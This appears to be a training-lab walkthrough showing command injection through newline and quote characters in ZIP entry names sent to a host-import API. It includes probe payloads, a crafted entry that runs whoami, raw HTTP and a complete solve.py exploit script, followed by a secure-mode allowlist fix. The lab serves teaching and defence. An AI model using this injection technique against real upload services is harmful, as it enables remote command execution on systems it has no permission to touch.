# Walkthrough — Automation API: entry names inside a host import archive

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` (OpenAPI at
`/api/openapi.json`) · **Worker:** `import-api-01` (Debian, `bash -c`, `file`) · **Level:** Very Hard

This lab meets two of the Very Hard rules: **an unusual way in** (the vulnerable input is not a request parameter
but the names of the files *inside* an uploaded ZIP) and **layered defences** (NexaOps checks the upload's own
name, size and signature; the import service checks every entry name against a list of forbidden characters, a
`.csv` suffix and a length limit before anything runs).

## 1. Get a key and read the route

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account**) and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/api/openapi.json" | python3 -m json.tool | grep -A12 '"/v2/inventory/imports"'
   ```

2. `POST /api/v2/inventory/imports` takes `multipart/form-data` with a field `archive`: a ZIP (up to 1 MB) of CSV
   files with the columns `hostname,site,role`. `GET` on the same path lists earlier imports (`IMP-1001`).

## 2. Use the feature normally

3. Build a small import and send it:

   ```bash
   printf 'hostname,site,role\napp-02.nexaops.internal,FRA1,application\n' > fra1-new-hosts.csv
   zip -q hosts.zip fra1-new-hosts.csv
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -F "archive=@hosts.zip" "$NX/api/v2/inventory/imports"
   ```

   ```json
   {"archive":"hosts.zip","entries":[{"name":"fra1-new-hosts.csv","rows":1,"type":"text/csv"}],
    "importId":"IMP-1002","importedBy":"import-api-01","output":["text/csv"], ...}
   ```

   `type` and `output` are the output of a command that identifies each file — `file --mime-type` prints exactly
   `text/csv`. Each entry's **name** goes to that command.

## 3. Map the layers

4. **NexaOps (the upload).** The upload's own name must be a plain `.zip` name, the body must start with the ZIP
   signature `PK\x03\x04`, and it must stay under 1 MB:

   ```bash
   cp hosts.zip 'x;id.zip'; curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -F "archive=@x;id.zip;filename=x;id.zip" "$NX/api/v2/inventory/imports"
   # {"error":{"code":"invalid_file_name","message":"The archive must be a .zip file with a plain name ..."}}
   ```

   The upload name is a dead end. NexaOps never looks *inside* the archive.

5. **The import service (the entries).** Build archives with odd entry names (Python's `zipfile` writes any
   name) and read the refusals:

   ```python
   import io, zipfile
   def archive(*names):
       buf = io.BytesIO()
       with zipfile.ZipFile(buf, "w") as zf:
           for n in names:
               zf.writestr(n, "hostname,site,role\n")
       return buf.getvalue()
   ```

   `a;b.csv`, `a$(id).csv`, `` a`id`.csv ``, `a|b.csv`, `a&b.csv`, `a b.csv`, `a>b.csv`, `../a.csv`, `a/b.csv`
   and `notes.txt` all come back as `400`: *Entry 'a;b.csv' is not allowed. Entry names must be plain .csv file
   names (no directories, spaces or ; & | $ ` < > characters, at most 64 characters).*

   Not on the list: the **single quote** and the **line break**. An entry named `a'b.csv` is accepted, and its
   `type` turns into an error such as `cannot open 'imports/IMP-1003/ab.csv'` — the quote vanished. The name sits
   between single quotes in a shell command line: `file -b --mime-type 'imports/<id>/<entry>'`.

## 4. Break out with a quote and line breaks

6. A quote closes the quoting; `;`, `&` and `|` are blocked, but a **newline** separates commands in a shell just
   as well, and a ZIP entry name may contain one. The entry name

   ```text
   a'
   whoami
   '.csv
   ```

   (Python: `"a'\nwhoami\n'.csv"`) passes every check: no blocked character, ends with `.csv`, 15 characters. The
   service runs:

   ```bash
   file -b --mime-type 'imports/IMP-1004/a'
   whoami
   '.csv'
   ```

   The first line fails (`cannot open`), the second runs `whoami`, the third is a harmless "command not found".

7. Build the archive and upload it:

   ```bash
   python3 - <<'PY'
   import zipfile
   with zipfile.ZipFile("hosts-2026-12.zip", "w") as zf:
       zf.writestr("fra1-new-hosts.csv", "hostname,site,role\napp-02.nexaops.internal,FRA1,application\n")
       zf.writestr("a'\nwhoami\n'.csv", "hostname,site,role\n")
   PY
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -F "archive=@hosts-2026-12.zip" "$NX/api/v2/inventory/imports"
   ```

   ```json
   {"entries":[{"name":"fra1-new-hosts.csv","rows":1,"type":"text/csv"},
               {"name":"a'\nwhoami\n'.csv","rows":0,"type":"cannot open `imports/IMP-1004/a' (No such file or directory)"}],
    "output":["text/csv","cannot open `imports/IMP-1004/a' (No such file or directory)","svc-agent",
              "bash: line 3: .csv: command not found"], ...}
   ```

   `svc-agent` is the answer of `whoami`.

The same request as raw HTTP (the archive bytes shortened):

```http
POST /api/v2/inventory/imports HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: multipart/form-data; boundary=b0undary

--b0undary
Content-Disposition: form-data; name="archive"; filename="hosts-2026-12.zip"
Content-Type: application/zip

PK\x03\x04 ... fra1-new-hosts.csv ... a'\nwhoami\n'.csv ...
--b0undary--
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `import-api-01` reports a `whoami` execution inside an `imports.process` operation (a host
import) in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. The normal import (`fra1-new-hosts.csv`) still returns `text/csv` and its row count.
3. The crafted archive gets `400`: *Entry names may only contain letters, digits, dots, dashes and underscores and
   must end with .csv.* Nothing runs.

## Why the fix works

```python
if not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]{0,59}\.csv", name):     # an allowlist, not a denylist
    raise UserError(...)
stored = folder / f"entry-{number}.csv"                                   # a generated name on disk
ctx.run(["file", "-b", "--mime-type", "--", str(stored.relative_to(ctx.ws))])   # an argument vector
```

The entry name is only data: it is never part of a command line, so no character in it can matter. The allowlist
is a second line of defence, not the first. A denylist — however many layers repeat it — loses as soon as the
author forgets one character, here a quote and a line break.

## Solution script

`solve.py` in this lab's folder does all of the above with the Python standard library: it signs in, copies the
API key from My account, builds the archive and uploads it.

```bash
python3 solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 42 solution: run `whoami` on import-api-01 through the name of an entry inside a host import archive.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in to NexaOps as marcus.chen, copies the API key from My account, builds a ZIP whose second entry is named
a'<newline>whoami<newline>'.csv and uploads it to POST /api/v2/inventory/imports. Python standard library only.
"""
import argparse
import http.cookiejar
import io
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile

HOSTS = "hostname,site,role\napp-02.nexaops.internal,FRA1,application\ndb-02.nexaops.internal,FRA1,database\n"
ENTRY = "a'\nwhoami\n'.csv"          # the quote ends bash's quoting, each line break starts a new command


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def request(method, url, key, body=None, content_type=None):
    headers = {"Authorization": f"Bearer {key}"}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(url, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def host_archive():
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("fra1-new-hosts.csv", HOSTS)
        archive.writestr(ENTRY, HOSTS)
    return buffer.getvalue()


def multipart(field, filename, data, content_type):
    boundary = uuid.uuid4().hex
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
            f"Content-Type: {content_type}\r\n\r\n").encode() + data + f"\r\n--{boundary}--\r\n".encode()
    return body, f"multipart/form-data; boundary={boundary}"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")

    status, earlier = request("GET", f"{base}/api/v2/inventory/imports", key)
    if status != 200:
        fail(f"GET /api/v2/inventory/imports answered {status}")
    print(f"[+] {len(earlier['imports'])} earlier import(s); uploading hosts-2026-12.zip with a crafted entry name")

    body, content_type = multipart("archive", "hosts-2026-12.zip", host_archive(), "application/zip")
    status, result = request("POST", f"{base}/api/v2/inventory/imports", key, body, content_type)
    if status != 201:
        fail(f"import refused ({status}): {result.get('error', {}).get('message', result)}")
    for entry in result["entries"]:
        print(f"    entry {entry['name']!r}: {entry['type']}, {entry['rows']} rows")
    answers = [line for line in result["output"] if re.fullmatch(r"[a-z_][a-z0-9_-]*", line)]
    if not answers:
        fail("no command output in the import answer:\n    " + "\n    ".join(result["output"]))
    print(f"[+] whoami ran on {result['importedBy']} during import {result['importId']}: {answers[0]}")


if __name__ == "__main__":
    main()
```
